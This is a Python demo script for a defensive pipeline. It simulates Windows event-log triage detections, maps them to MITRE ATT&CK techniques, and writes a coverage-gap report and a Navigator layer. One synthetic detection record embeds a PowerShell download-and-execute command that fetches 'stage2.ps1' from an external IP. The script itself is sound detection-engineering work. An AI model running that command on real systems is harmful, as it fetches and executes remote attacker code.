#!/usr/bin/env python3
"""
EVTX-to-Sentinel Pipeline Demo

Demonstrates how evtx-triage and sentinel-coverage-dashboard work together:
1. evtx-triage parses Windows event logs and detects suspicious patterns
2. sentinel-coverage-dashboard maps detections to MITRE ATT&CK
3. Gap analysis shows where additional coverage is needed

This script uses synthetic data to demonstrate the pipeline.
Run the actual tools for real analysis.
"""
import json
from datetime import datetime, timezone
from pathlib import Path


BANNER = """
================================================================================
  EVTX-TO-SENTINEL PIPELINE
  evtx-triage  -->  sentinel-coverage-dashboard  -->  ATT&CK Gap Analysis
================================================================================
"""


def simulate_evtx_triage() -> dict:
    """Simulate evtx-triage parsing Windows event logs."""
    print("\n[1/3] Running evtx-triage on collected event logs...")
    print("      Input: Security.evtx, Sysmon.evtx, PowerShell.evtx")
    print()

    detections = [
        {
            "rule": "Suspicious PowerShell Execution",
            "event_id": 4104,
            "source": "PowerShell.evtx",
            "timestamp": "2026-11-29T14:23:11Z",
            "severity": "high",
            "details": {
                "command": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.44/stage2.ps1')",
                "user": "CORP\\jsmith",
                "host": "WS-FINANCE-04",
            },
            "mitre": ["T1059.001"],
        },
        {
            "rule": "LSASS Memory Access",
            "event_id": 10,
            "source": "Sysmon.evtx",
            "timestamp": "2026-11-29T14:25:33Z",
            "severity": "critical",
            "details": {
                "source_process": "rundll32.exe",
                "target_process": "lsass.exe",
                "access_mask": "0x1010",
                "user": "CORP\\jsmith",
                "host": "WS-FINANCE-04",
            },
            "mitre": ["T1003.001"],
        },
        {
            "rule": "New Service Creation",
            "event_id": 7045,
            "source": "Security.evtx",
            "timestamp": "2026-11-29T14:26:01Z",
            "severity": "medium",
            "details": {
                "service_name": "WindowsUpdateHelper",
                "binary_path": "C:\\ProgramData\\svc.exe",
                "user": "NT AUTHORITY\\SYSTEM",
                "host": "WS-FINANCE-04",
            },
            "mitre": ["T1543.003"],
        },
        {
            "rule": "Lateral Movement via PsExec",
            "event_id": 5145,
            "source": "Security.evtx",
            "timestamp": "2026-11-29T14:28:45Z",
            "severity": "high",
            "details": {
                "share": "\\\\DC01\\ADMIN$",
                "file": "PSEXESVC.exe",
                "user": "CORP\\jsmith",
                "host": "DC01",
            },
            "mitre": ["T1570", "T1021.002"],
        },
        {
            "rule": "Scheduled Task Created via CLI",
            "event_id": 4698,
            "source": "Security.evtx",
            "timestamp": "2026-11-29T14:30:12Z",
            "severity": "medium",
            "details": {
                "task_name": "\\Microsoft\\Windows\\UpdateCheck",
                "command": "C:\\ProgramData\\beacon.exe",
                "user": "CORP\\jsmith",
                "host": "DC01",
            },
            "mitre": ["T1053.005"],
        },
    ]

    for d in detections:
        sev = d["severity"].upper()
        techniques = ", ".join(d["mitre"])
        print(f"      [{sev:8s}] {d['rule']}")
        print(f"               Host: {d['details']['host']} | User: {d['details']['user']} | ATT&CK: {techniques}")

    print(f"\n      Total detections: {len(detections)}")
    print(f"      Critical: {sum(1 for d in detections if d['severity'] == 'critical')}")
    print(f"      High:     {sum(1 for d in detections if d['severity'] == 'high')}")
    print(f"      Medium:   {sum(1 for d in detections if d['severity'] == 'medium')}")

    return {"detections": detections, "hosts_analyzed": 3, "events_processed": 48521}


def simulate_sentinel_coverage(detections: list[dict]) -> dict:
    """Simulate sentinel-coverage-dashboard mapping detections to ATT&CK."""
    print("\n[2/3] Running sentinel-coverage-dashboard for ATT&CK mapping...")
    print()

    detected_techniques = set()
    for d in detections:
        detected_techniques.update(d["mitre"])

    all_techniques = {
        "T1059.001": {"name": "PowerShell", "tactic": "Execution"},
        "T1003.001": {"name": "LSASS Memory", "tactic": "Credential Access"},
        "T1543.003": {"name": "Windows Service", "tactic": "Persistence"},
        "T1570": {"name": "Lateral Tool Transfer", "tactic": "Lateral Movement"},
        "T1021.002": {"name": "SMB/Windows Admin Shares", "tactic": "Lateral Movement"},
        "T1053.005": {"name": "Scheduled Task", "tactic": "Persistence"},
        "T1566.001": {"name": "Spearphishing Attachment", "tactic": "Initial Access"},
        "T1071.001": {"name": "Web Protocols", "tactic": "Command and Control"},
        "T1486": {"name": "Data Encrypted for Impact", "tactic": "Impact"},
        "T1048": {"name": "Exfiltration Over Alternative Protocol", "tactic": "Exfiltration"},
        "T1078": {"name": "Valid Accounts", "tactic": "Defense Evasion"},
        "T1027": {"name": "Obfuscated Files or Information", "tactic": "Defense Evasion"},
    }

    coverage = {}
    for tid, info in all_techniques.items():
        status = "detected" if tid in detected_techniques else "gap"
        coverage[tid] = {**info, "status": status}

    covered = sum(1 for c in coverage.values() if c["status"] == "detected")
    total = len(coverage)

    print(f"      ATT&CK Coverage: {covered}/{total} techniques ({100*covered//total}%)")
    print()

    by_tactic: dict[str, list] = {}
    for tid, info in coverage.items():
        tactic = info["tactic"]
        by_tactic.setdefault(tactic, []).append((tid, info))

    for tactic, entries in sorted(by_tactic.items()):
        print(f"      {tactic}:")
        for tid, info in entries:
            icon = "COVERED" if info["status"] == "detected" else "GAP    "
            print(f"        [{icon}] {tid} {info['name']}")

    gaps = [
        {"technique_id": tid, **info}
        for tid, info in coverage.items()
        if info["status"] == "gap"
    ]

    print(f"\n      Coverage gaps found: {len(gaps)}")
    for g in gaps:
        print(f"        - {g['technique_id']} {g['name']} ({g['tactic']})")

    return {
        "coverage": coverage,
        "covered_count": covered,
        "total_count": total,
        "gaps": gaps,
    }


def build_navigator_layer(coverage: dict) -> dict:
    """Build ATT&CK Navigator layer JSON."""
    print("\n[3/3] Building ATT&CK Navigator layer...")

    techniques = []
    for tid, info in coverage.items():
        color = "#31a354" if info["status"] == "detected" else "#e31a1c"
        score = 100 if info["status"] == "detected" else 0
        techniques.append({
            "techniqueID": tid,
            "tactic": info["tactic"].lower().replace(" ", "-"),
            "color": color,
            "score": score,
            "comment": f"{'Detected' if info['status'] == 'detected' else 'Gap'}: {info['name']}",
            "enabled": True,
        })

    layer = {
        "name": "EVTX Triage Coverage",
        "versions": {"attack": "14", "navigator": "4.9.1", "layer": "4.5"},
        "domain": "enterprise-attack",
        "description": "Coverage map from evtx-triage detections",
        "sorting": 3,
        "layout": {"layout": "side", "showID": True, "showName": True},
        "hideDisabled": False,
        "techniques": techniques,
        "gradient": {
            "colors": ["#e31a1c", "#31a354"],
            "minValue": 0,
            "maxValue": 100,
        },
        "legendItems": [
            {"label": "Detected", "color": "#31a354"},
            {"label": "Gap", "color": "#e31a1c"},
        ],
    }

    print(f"      Navigator layer: {len(techniques)} techniques mapped")
    return layer


def main() -> None:
    print(BANNER)

    triage = simulate_evtx_triage()
    sentinel = simulate_sentinel_coverage(triage["detections"])
    layer = build_navigator_layer(sentinel["coverage"])

    output_dir = Path("output")
    output_dir.mkdir(exist_ok=True)

    layer_path = output_dir / "evtx_coverage_layer.json"
    with open(layer_path, "w") as f:
        json.dump(layer, f, indent=2)

    report_path = output_dir / "evtx_sentinel_report.json"
    report = {
        "pipeline": "evtx-to-sentinel",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "events_processed": triage["events_processed"],
        "hosts_analyzed": triage["hosts_analyzed"],
        "detections": len(triage["detections"]),
        "techniques_covered": sentinel["covered_count"],
        "techniques_total": sentinel["total_count"],
        "coverage_pct": round(100 * sentinel["covered_count"] / sentinel["total_count"], 1),
        "gaps": [
            {"id": g["technique_id"], "name": g["name"], "tactic": g["tactic"]}
            for g in sentinel["gaps"]
        ],
        "navigator_layer": str(layer_path),
    }
    with open(report_path, "w") as f:
        json.dump(report, f, indent=2)

    print(f"\n{'=' * 80}")
    print("  PIPELINE COMPLETE")
    print(f"{'=' * 80}")
    print(f"  Navigator layer:  {layer_path}")
    print(f"  Report:           {report_path}")
    print(f"  Events processed: {triage['events_processed']:,}")
    print(f"  Detections:       {len(triage['detections'])}")
    print(f"  ATT&CK coverage:  {sentinel['covered_count']}/{sentinel['total_count']} ({report['coverage_pct']}%)")
    print(f"  Gaps:             {len(sentinel['gaps'])}")
    print(f"{'=' * 80}\n")


if __name__ == "__main__":
    main()
